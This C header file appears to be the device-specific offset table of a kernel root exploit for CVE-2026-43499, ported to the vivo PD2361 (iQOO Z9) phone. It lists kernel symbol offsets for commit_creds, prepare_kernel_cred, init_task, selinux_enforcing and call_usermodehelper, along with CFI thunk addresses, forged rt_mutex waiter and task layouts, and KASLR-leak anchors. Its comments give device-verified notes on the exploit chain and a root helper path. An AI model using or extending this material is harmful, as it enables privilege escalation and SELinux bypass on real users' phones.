#ifndef OFFSET_H
#define OFFSET_H

// vivo PD2361 (China iQOO Z9, V2361A) port -- Qualcomm Snapdragon 7 Gen 3
// (SM7550-AB).  Kernel: 5.15.197-g00fefc828120-dirty, raw ARM64 Image from
// the 16.2.12.2.W10.V000L1 firmware dump.
//
// Everything below was derived offline from the raw kernel Image:
//   - embedded kallsyms table (symbols)  -> token_table/names/relative_base
//     walk, image offset = VA - 0xffffffc008000000
//   - AArch64 mini-disassembly (caller offsets, kmalloc_slab type indices,
//     remove_waiter CVE shape, PAC-ret/SCS/CFI presence)
//
// Same android13-8 5.15 family as the hardware-verified iqoo-z9-5g profile,
// so the struct layouts and tuning values carry over; only the symbol
// offsets, the physical placement and the tracefs anchors differ
// (MediaTek Dimensity 7200 vs Qualcomm SM7550).
//
// Verified on device (16.2.12.2.W10.V000L1, v0.0.5/v0.0.6 runs):
//   - P0_PHYS_OFFSET / P0_KERNEL_PHYS_LOAD 0x80000000, phys delta 0
//   - tracefs event id 110, vfork caller 0x14f810, sched caller 0x2804c4
//   - KASLR leak + controlled mm + rb_erase plant all land; the fake
//     waiter shape in the log is exactly the planted geometry
// Verified offline (Image + BTF + disassembly):
//   - configfs_buffer / configfs_bin_attribute / rt_mutex_waiter layouts
//   - configfs_read_iter / configfs_bin_write_iter control flow
//   - ashmem SET_NAME lands at asa->name + 11 (strscpy prefix prepend)
//   - MM_STRUCT_SZ 0x400 covers BTF mm_struct size 0x3e0
//
// Stack carriers on this kernel:
//   - sigreturn is UNUSABLE (see SIGRETURN_FPSIMD_WAITER_OFF below)
//   - MCAST (STACK_WRITER=1) with an ICMPv6 ping carrier reaches the stale
//     waiter; the build forces it (UDPv6 carrier is 0x50 too deep)
//
// Still unverified on device: pipe physrw stage (never reached yet).
//
// Known device deltas vs the iqoo-z9-5g MTK profile:
//   - no copy_splice_read symbol; COPY_SPLICE_READ = generic_file_splice_read
//   - configfs symbols are the plain 5.15 names (configfs_read_iter etc.)
//   - kmalloc_slab disasm: `tst w1,#0x10` + csinc -> CGROUP=1, RECLAIM=2,
//     row stride 0x70, no dma-kmalloc caches -> KMALLOC_CACHE_TYPES=3
//   - wait_for_vfork_done blocks via wait_for_common; the vfork caller is
//     the return address in wait_for_vfork_done itself (0x14f810)
//   - the on-device sched_blocked_reason caller observed in the first run
//     returns to 0x2804c4 (rcu_gp_fqs_loop, right after bl schedule_timeout);
//     schedule()'s own internal __schedule return site 0x18483c8 never shows
//     up in this kernel's blocked-reason events
//   - remove_waiter locks waiter->task's pi_lock but erases the waiter from
//     current's pi_waiters (x21+0x898): the CVE-2026-43499 shape is present
//   - PAC-ret (paciasp/autiasp) + SCS (x18) + Clang CFI with .cfi_jt thunks
//     of the form `bti c; b <func>`

#ifndef MM_STRUCT_SZ
#define MM_STRUCT_SZ 0x400
#endif

#define KMALLOC_CGROUP_TYPE 1
#define KMALLOC_CACHE_TYPES 3

#define MM_ORDER 3
#define KSNITCH_COLLISIONS 4
#define KERNELSNITCH_VERBOSE 0
#define KERNELSNITCH_MTE_ENABLED 0
#define KERNELSNITCH_THRESHOLD_MULT 10
#define FAKE_WAITER_PRIO 130
#define PSELECT_ENTER_DELAY_USEC 50000

#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define SLIDE_MCAST_DOMAIN AF_INET6
#define SLIDE_MCAST_LEVEL IPPROTO_IPV6
#define SLIDE_MCAST_OPTION MCAST_JOIN_SOURCE_GROUP
#define SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS 2
#define FOPS_KERNEL_PAGE_SETUP_ATTEMPTS 2
#define BUILD_VARIANT_LABEL "pd2361-tracefs-shaped-configfs-pipe-root"
#define APP_PHYS_P0_ORACLE 1
#define APP_TRACEFS_SLIDE 1
#define APP_CLOSED_FOPS_ROUTE 1
#define APP_CONTROLLED_MM_GROUP_RECLAIM 1
#define APP_FOPS_ROUTE_COARSE_DELAY_USEC 50000
#define APP_FOPS_ROUTE_FINE_DELAY_TICKS \
  0ULL, 0x10ULL, 0x20ULL, 0x30ULL, 0x40ULL, 0x60ULL, 0x80ULL, 0x18ULL
#define APP_FOPS_BEFORE_PIPE 1
#define APP_EXACT_PIPE_BUFFER_ONLY 1
#define APP_PRODUCTION_STACK_PI_RIGHT_ONLY 1
#define APP_ROOT_REF_HOLDER_REQUIRED 0
#define DEFAULT_EXPLOIT_ATTEMPTS 8
#else
#define BUILD_VARIANT_LABEL "pd2361-root-umh"
#endif

#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT \
  "vivo/PD2361/PD2361:16/BP2A.250605.031.A3/compiler260723204753:user/release-keys"
#endif

#define KIMAGE_TEXT_BASE 0xffffffc008000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
#ifndef P0_PHYS_OFFSET
#define P0_PHYS_OFFSET 0x80000000ULL
#endif
#ifndef P0_KERNEL_PHYS_LOAD
#define P0_KERNEL_PHYS_LOAD 0x80000000ULL
#endif

#define SKB_DATA_DELTA (-0xe80LL)
#define SKB_SEND_SIZE 0x8e80
#define SKB_RECLAIM_SENDS 64
#define APP_SLIDE_RECLAIM_SENDS 64
#define PIPE_MAX_ATTEMPTS 12

#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_WAITER_WAKE_STATE 0
#define SLIDE_LOCK_OWNER_VALUE 0ULL
#define SLIDE_WAIT_NSEC 2000000000L
#define SLIDE_REQUEUE_ARM_USEC 100000
#define SLIDE_USE_FAKE_TASK 1
#define LEGACY_RT_MUTEX_WAITER 0
#define COMPACT_RT_MUTEX_WAITER 1
#define SLIDE_RB_PARENT_TYPE_RESTORE 1ULL
// sched_blocked_reason event id, as reported at runtime by
// /sys/kernel/tracing/events/sched/sched_blocked_reason/id on the
// 5.15.197-g00fefc828120-dirty PD2361 kernel (the MTK iqoo-z9-5g
// kernel reports 108; the event enumeration differs on SM7550).
#define SLIDE_TRACEFS_EVENT_ID 110
// wait_for_vfork_done: return address after `bl wait_for_common` (0x14f80c).
// The worker anchor duplicates the vfork one on purpose: WORKER must be a
// non-#ifdef anchor, and the vfork return address is an unconditional hit
// for worker_thread stacks that passed through wait_for_vfork_done.
#define SLIDE_TRACEFS_WORKER_CALLER_OFF 0x0014f810ULL
#define SLIDE_TRACEFS_VFORK_CALLER_OFF 0x0014f810ULL
// This kernel runs PAC-ret (paciasp/autiasp on every function). Saved PCs
// carry APIAKey PAC bits in [54:48].  Stripping is a no-op on non-PAC PCs
// and only normalizes PAC'd ones.
#define SLIDE_TRACEFS_STRIP_PAC 1
// sched-context anchor: on-device blocked-reason events record the return
// address in rcu_gp_fqs_loop right after `bl schedule_timeout` (0x2804c0);
// the first run leaked through the vfork anchor only because this slot was
// still pointing at schedule()'s internal 0x18483c4 return, which never
// appears in the trace buffer on this kernel.
#define SLIDE_TRACEFS_SCHED_CALLER_OFF 0x002804c4ULL
// The matching GKI source uses strncpy_from_user()/strscpy() for SET_NAME.
#define ASHMEM_RAW_NAME_BLOB 0
#define ASHMEM_READ_DIAGNOSTICS 1
// RELR-relocated image: the tracefs parse computes base = caller - anchor
// and validates against the whole kernel VA window.
#define SLIDE_TRACEFS_MAX_CANDIDATE 0x20000000000ULL
#define SLIDE_MAX_OFFSET 0x20000000000ULL
#define SLIDE_P0_OFFSET_CANDIDATES \
  0x000000ULL, 0x010000ULL, 0x020000ULL, 0x030000ULL, \
  0x040000ULL, 0x050000ULL, 0x060000ULL, 0x070000ULL, \
  0x080000ULL, 0x090000ULL, 0x0a0000ULL, 0x0b0000ULL, \
  0x0c0000ULL, 0x0d0000ULL, 0x0e0000ULL, 0x0f0000ULL, \
  0x100000ULL, 0x110000ULL, 0x120000ULL, 0x130000ULL, \
  0x140000ULL, 0x150000ULL, 0x160000ULL, 0x170000ULL, \
  0x180000ULL, 0x190000ULL, 0x1a0000ULL, 0x1b0000ULL, \
  0x1c0000ULL, 0x1d0000ULL, 0x1e0000ULL, 0x1f0000ULL
#define SLIDE_MAX_ATTEMPTS 32

#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define ROUTE_WAIT_SECONDS 8
#define SLIDE_KSNITCH_APPENDED_FUTEXES 2048
#define SLIDE_KSNITCH_REPEAT_MEASUREMENT 64
#define SLIDE_KSNITCH_AVERAGE 8
#define SLIDE_BANK_SLOTS 4
#define SLIDE_BANK_TASK_OFF 0x1000
#define SLIDE_BANK_TASK_STRIDE 0x1c0
#define SLIDE_BANK_LOCK_OFF 0x5200
#define SLIDE_BANK_SLOT_STRIDE 0x100
#define SLIDE_BANK_WAITER_OFF 0x40
#define SLIDE_STACK_WRITER_MCAST 1
#define SLIDE_STACK_WRITER_SIGRETURN 2
#ifndef SLIDE_STACK_WRITER
#error pd2361 stack writer must be set by the build
#endif
// Stack-depth convention: depth is measured down from the C syscall-entry
// SP.  A local at sp+N is at (frame depth - N), not (frame depth + N).
//
// MCAST carrier MUST be an ICMPv6 ping socket (SLIDE_MCAST_PROTOCOL =
// IPPROTO_ICMPV6): pingv6_prot.setsockopt is ipv6_setsockopt DIRECTLY
// (verified in the Image ops table).  A UDPv6 socket (protocol 0) inserts
// udpv6_setsockopt (frame 0x50) between sock_common_setsockopt and
// ipv6_setsockopt, pushing greqs to depth 0x3e0 where the 0x108 stamp can
// no longer cover the waiter (task/lock never copied) -- this is exactly
// what the v0.0.7 device run showed (carrier returned EADDRNOTAVAIL but
// every forged-configfs op read 0: the stale waiter survived untouched).
//
// Ping chain: __arm64_sys_setsockopt(0x10) + __sys_setsockopt(0x80) +
// sock_common_setsockopt(0x40) + ipv6_setsockopt(0x40) +
// do_ipv6_setsockopt(0x60 + 0x260), with greqs at sp+0x40 = depth 0x390.
//
// Stale waiter (PD2361, vivo LTO frame layout): __arm64_sys_futex(0xa0) +
// do_futex(0xd0) + futex_wait_requeue_pi(0x1c0), with tree_entry at
// sp+0x28 -> A = S - 0x308; the fake waiter spans [S-0x308, S-0x2b0).
// Therefore the MCAST stamp starts its fake waiter at 0x390 - 0x308 = 0x88
// (window (0x288, 0x390] fully covers it).
#define MCAST_WAITER_OFF 0x88
#define SLIDE_MCAST_PROTOCOL IPPROTO_ICMPV6
// The sigreturn writer cannot reach the stale waiter on this kernel:
// restore_fpsimd_context's user_fpsimd local sits at depth 0x2c0
// (__arm64_sys_rt_sigreturn 0x50 + restore_sigframe 0x50 + frame 0x220,
// local at sp+0x0), which only covers waiter bytes +0x48..0x58, and the
// sigframe has no SVE record (record 1 is the ESR context, magic
// 0x45535201), so neither restore path can land the fake waiter at
// depth 0x308.  Values kept defined but harmless; MCAST is the carrier.
#define SIGRETURN_FPSIMD_WAITER_OFF 0x08
#define SIGRETURN_SVE_WAITER_OFF 0x8
#define SIGRETURN_GROW_SVE 1
#define SIGRETURN_SVE_ZREGS_OFF 0x10
#define P0_ORACLE_GATE_SLOT 0
#define P0_ORACLE_PROBE_SLOT 1
#define P0_ORACLE_GATE_RESTORE_SLOT 2
#define P0_ORACLE_PROBE_RESTORE_SLOT 3
#define P0_ORACLE_GATE_PAGE_OFF 0x0e80
#define P0_ORACLE_GATE_OBJECT_INDEX 1
#define P0_ORACLE_PROBE_OFFSET 0x1f0000ULL
#define P0_FINGERPRINT_HEADER \
  "targets/pd2361/p0_fingerprint.h"
#endif

#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff9000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffff9000000000ULL
#define VMEMMAP_START 0xfffffffe00000000ULL

#define MM_DMA32_ALIAS_START 0xffffff8000000000ULL
#define MM_DMA32_ALIAS_END 0xffffff8080000000ULL
#define MM_NORMAL_ALIAS_START MM_DMA32_ALIAS_END
#define MM_NORMAL_ALIAS_END KERNELSNITCH_IDENTITY_END

#define APPENDED_FUTEXES 4096
#define REPEAT_MEASUREMENT 128
#define AVERAGE 8
#define KERNELSNITCH_BASELINE_SAMPLES 8
#define KERNELSNITCH_BASELINE_QUANTILE 1
#define S918_PAGE_SCAN_MAX 256
#define S918_KSNITCH_HINT_COLLISIONS 2
#define S918_KSNITCH_FULL_COLLISIONS 5
#define S918_DMA32_SKIP_SLABS 8
#define S918_TRIGGER_SLABS 24
#define S918_SKB_SENDS 256
#define S918_SKB_SNDBUF 8388608
#define S918_RECLAIM_SOCKET_PAIRS 32

#define TASK_STRUCT_CRED_OFF      0x798ULL
#define TASK_STRUCT_REAL_CRED_OFF 0x790ULL
#define FAKE_TASK_TASK_GROUP_OFF  0x400ULL

#define INIT_TASK_OFF             0x02ef0d00ULL
#define PREPARE_KERNEL_CRED_OFF   0x001ae06cULL
#define COMMIT_CREDS_OFF          0x001aec64ULL
#define OVERRIDE_CREDS_OFF        0x001ae9ecULL
#define ROOT_TASK_GROUP_OFF       0x03009b40ULL
#define SELINUX_ENFORCING_OFF     0x0313d7e8ULL
#define KMALLOC_CACHES_OFF        0x02335490ULL
#define ANON_PIPE_BUF_OPS_OFF     0x02153670ULL
#define SYSTEM_UNBOUND_WQ_OFF     0x02d60c18ULL
#define CALL_USERMODEHELPER_EXEC_WORK_OFF 0x001900f4ULL
#define CALL_USERMODEHELPER_EXEC_WORK_CFI_JT_OFF 0x01844c50ULL

#define ASHMEM_FOPS_OFF           0x022d2758ULL
// struct miscdevice ashmem_misc (minor=0xff @+0, name="ashmem" @+8,
// fops=&ashmem_fops @+0x10, confirmed by .data words at 0x2f3fc70):
// the stack writer must replace the ->fops FIELD, not the struct itself.
#define ASHMEM_MISC_FOPS_OFF      0x02f3fc80ULL
#define ASHMEM_IOCTL_OFF          0x011f0190ULL
#define ASHMEM_COMPAT_IOCTL_OFF   0x011f0834ULL
#define ASHMEM_MMAP_OFF           0x011f0894ULL
#define ASHMEM_OPEN_OFF           0x011f0b88ULL
#define ASHMEM_RELEASE_OFF        0x011f0c30ULL
#define ASHMEM_SHOW_FDINFO_OFF    0x011f0cc0ULL
#define CONFIGFS_READ_ITER_OFF    0x0070bdf4ULL
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x0070c934ULL
#define COPY_SPLICE_READ_OFF      0x00658d98ULL
#define NOOP_LLSEEK_OFF           0x005e2fd4ULL

/* This image has Clang CFI enabled.  Function pointers stored in kernel
 * file_operations tables use the corresponding .cfi_jt thunks; pointing a
 * forged table at the direct function bodies reaches __cfi_check_fail. */
#define ASHMEM_IOCTL_CFI_JT_OFF       0x0183d388ULL
#define ASHMEM_COMPAT_IOCTL_CFI_JT_OFF 0x0183d390ULL
#define ASHMEM_MMAP_CFI_JT_OFF        0x01823010ULL
#define ASHMEM_OPEN_CFI_JT_OFF        0x01835d18ULL
#define ASHMEM_RELEASE_CFI_JT_OFF     0x01835d20ULL
#define ASHMEM_SHOW_FDINFO_CFI_JT_OFF 0x018231a0ULL
#define CONFIGFS_READ_ITER_CFI_JT_OFF 0x01822db0ULL
#define CONFIGFS_BIN_WRITE_ITER_CFI_JT_OFF 0x01822dc8ULL
#define COPY_SPLICE_READ_CFI_JT_OFF   0x01823110ULL
#define NOOP_LLSEEK_CFI_JT_OFF        0x0181fc28ULL

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define ASHMEM_IOCTL_CFI_JT (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_CFI_JT_OFF)
#define ASHMEM_COMPAT_IOCTL_CFI_JT \
  (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_CFI_JT_OFF)
#define ASHMEM_MMAP_CFI_JT (KIMAGE_TEXT_BASE + ASHMEM_MMAP_CFI_JT_OFF)
#define ASHMEM_OPEN_CFI_JT (KIMAGE_TEXT_BASE + ASHMEM_OPEN_CFI_JT_OFF)
#define ASHMEM_RELEASE_CFI_JT (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_CFI_JT_OFF)
#define ASHMEM_SHOW_FDINFO_CFI_JT \
  (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_CFI_JT_OFF)
#define CONFIGFS_READ_ITER_CFI_JT \
  (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_CFI_JT_OFF)
#define CONFIGFS_BIN_WRITE_ITER_CFI_JT \
  (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_CFI_JT_OFF)
#define COPY_SPLICE_READ_CFI_JT \
  (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_CFI_JT_OFF)
#define NOOP_LLSEEK_CFI_JT (KIMAGE_TEXT_BASE + NOOP_LLSEEK_CFI_JT_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define SYSTEM_UNBOUND_WQ (KIMAGE_TEXT_BASE + SYSTEM_UNBOUND_WQ_OFF)
#define CALL_USERMODEHELPER_EXEC_WORK (KIMAGE_TEXT_BASE + CALL_USERMODEHELPER_EXEC_WORK_OFF)
#define CALL_USERMODEHELPER_EXEC_WORK_CFI_JT \
  (KIMAGE_TEXT_BASE + CALL_USERMODEHELPER_EXEC_WORK_CFI_JT_OFF)

#define ROOT_UMH_PATH "/data/local/tmp/cve-2026-43499-root"
#define ROOT_UMH_WORK_OFF 0x6000
#define ROOT_UMH_DATA_OFF 0x6200

#define SLIDE_NFULNL_LOGGER_NAME_OFF 0x0201d236ULL
#define SLIDE_NFULNL_LOGGER_OBJECT_OFF 0x02d62268ULL
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF 0x02ee4950ULL
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF 0x031596d9ULL

#define SLIDE_NFULNL_LOGGER_NAME_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_NAME_OFF)
#define SLIDE_NFULNL_LOGGER_OBJECT_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OBJECT_OFF)
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

#define LOCK_OFF 0x2210
#define W0_OFF 0x2350
#define FOPS_OFF 0x2000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x18
#define FAKE_WAITER_TASK_OFF 0x30
#define FAKE_WAITER_LOCK_OFF 0x38
#define FAKE_WAITER_WAKE_STATE_OFF 0x40
#define FAKE_WAITER_PRIO_OFF 0x44
#define FAKE_WAITER_DEADLINE_OFF 0x48
#define FAKE_WAITER_WW_CTX_OFF 0x50
#define FAKE_WAITER_LAYOUT_SIZE 0x58

#define FAKE_TASK_USAGE_OFF 0x38
#define FAKE_TASK_PRIO_OFF 0x7c
#define FAKE_TASK_NORMAL_PRIO_OFF 0x84
#define FAKE_TASK_PI_LOCK_OFF 0x884
#define FAKE_TASK_PI_WAITERS_OFF 0x898
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8a8
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8b0

#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

// Panic diagnostic (opt-in, GHOSTLOCK_PANIC_DEBUG=1 or the marker file
// /data/local/tmp/ghostlock-panic-debug): panic_on_oops int, verified in
// kallsyms (D 0xffffffc00ad80c84) and in the Image (initial value 1;
// panic_timeout = -1, so a panic halts for console/bbkpanic capture).
#define PANIC_ON_OOPS (KIMAGE_TEXT_BASE + 0x02d80c84ULL)

#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x20
#define POOL_NR_IDLE_OFF 0x34

#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x50
#define FOPS_COMPAT_IOCTL_OFF 0x58
#define FOPS_MMAP_OFF 0x60
#define FOPS_OPEN_OFF 0x70
#define FOPS_RELEASE_OFF 0x80
#define FOPS_SPLICE_READ_OFF 0xc8
#define FOPS_SHOW_FDINFO_OFF 0xe0

#endif
